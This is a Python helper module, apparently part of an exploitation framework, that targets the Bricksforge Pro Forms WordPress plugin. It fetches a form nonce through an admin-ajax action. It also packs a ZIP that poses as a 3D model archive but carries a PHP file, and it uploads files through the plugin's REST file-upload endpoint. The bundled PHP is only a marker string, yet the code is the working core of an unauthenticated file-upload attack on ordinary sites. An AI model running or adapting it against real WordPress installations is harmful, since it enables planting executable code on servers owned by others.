#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Bricksforge Pro Forms REST helpers (WordPress plugin HTTP surface)."""

from __future__ import annotations

import io
import json
import re
import secrets
import zipfile
from typing import Optional, Tuple

from core.framework.base_module import BaseModule


class Bricksforge_pro_forms(BaseModule):
    """Mixin: ``class Module(Exploit, Http_client, Wordpress, Bricksforge_pro_forms):``"""

    REST_UPLOAD = "/wp-json/bricksforge/v1/form_file_upload"
    REST_SUBMIT = "/wp-json/bricksforge/v1/form_submit"

    @staticmethod
    def build_zip_model_archive(
        *,
        glb_name: str = "probe.glb",
        extra_name: str = "probe.php",
        extra_body: bytes = b"<?php echo 'BFZIP'; ?>",
    ) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as archive:
            archive.writestr(glb_name, b"glTF")
            archive.writestr(extra_name, extra_body)
        return buf.getvalue()

    def bricksforge_join(self, suffix: str, base_path: str = "/") -> str:
        if hasattr(self, "wp_normalize_base_path"):
            base = self.wp_normalize_base_path(base_path or "/")
        else:
            base = (base_path or "/").rstrip("/") or ""
        if not suffix.startswith("/"):
            suffix = "/" + suffix
        return f"{base}{suffix}" if base != "/" else suffix

    def bricksforge_regenerate_nonce(self, base_path: str = "/") -> str:
        if not hasattr(self, "http_request"):
            return ""
        path = self.bricksforge_join("/wp-admin/admin-ajax.php", base_path)
        resp = self.http_request(
            method="POST",
            path=path,
            headers={"X-Requested-With": "XMLHttpRequest"},
            data={"action": "bricksforge_regenerate_nonce"},
            allow_redirects=False,
        )
        if not resp:
            return ""
        try:
            payload = json.loads(resp.text or "{}")
            return (
                payload.get("data", {}).get("nonce")
                or payload.get("nonce")
                or ""
            )
        except json.JSONDecodeError:
            match = re.search(r'"nonce"\s*:\s*"([^"]+)"', resp.text or "")
            return match.group(1) if match else ""

    def bricksforge_upload_multipart(
        self,
        *,
        nonce: str,
        filename: str,
        content_type: str,
        body: bytes,
        base_path: str = "/",
    ) -> Tuple[Optional[object], str]:
        boundary = f"BF{secrets.token_hex(8)}"
        raw = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="file[]"; filename="{filename}"\r\n'
            f"Content-Type: {content_type}\r\n\r\n"
        ).encode() + body + f"\r\n--{boundary}--\r\n".encode()
        resp = self.http_request(
            method="POST",
            path=self.bricksforge_join(self.REST_UPLOAD, base_path),
            headers={
                "X-WP-Nonce": nonce,
                "Content-Type": f"multipart/form-data; boundary={boundary}",
            },
            data=raw,
            allow_redirects=False,
        )
        return resp, boundary